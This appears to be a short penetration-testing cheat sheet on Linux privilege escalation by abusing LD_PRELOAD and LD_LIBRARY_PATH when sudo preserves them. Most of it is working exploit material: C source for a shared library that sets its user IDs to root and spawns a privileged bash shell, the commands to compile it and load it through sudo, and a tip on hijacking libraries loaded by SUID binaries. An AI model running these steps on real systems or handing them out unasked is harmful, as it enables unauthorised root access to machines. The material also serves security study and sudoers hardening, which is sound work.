# LD_PRELOAD and LD_LIBRARY_PATH Hijacking

When sudo preserves `env_keep += LD_PRELOAD` or `env_keep += LD_LIBRARY_PATH`, you can inject a shared library that executes arbitrary code as root.

### LD_PRELOAD

```c
// preload.c -- compile and load via sudo
#include <stdio.h>
#include <sys/types.h>
#include <stdlib.h>

void _init() {
    unsetenv("LD_PRELOAD");
    setresuid(0, 0, 0);
    system("/bin/bash -p");
}
```

```bash
# Compile
gcc -fPIC -shared -nostartfiles -o /tmp/preload.so preload.c

# Execute with sudo (requires env_keep += LD_PRELOAD in sudoers)
sudo LD_PRELOAD=/tmp/preload.so /usr/bin/any_allowed_command
```

### LD_LIBRARY_PATH

```bash
# Find shared libraries used by a sudo-allowed binary
ldd /usr/sbin/apache2

# Create a malicious replacement
# Target a library like libcrypt.so.1
gcc -fPIC -shared -o /tmp/libcrypt.so.1 preload.c

# Execute with sudo
sudo LD_LIBRARY_PATH=/tmp /usr/sbin/apache2
```

You can also hijack shared libraries loaded by SUID binaries. Use `strace` to find missing library loads from writable directories, then place your malicious `.so` there.

---
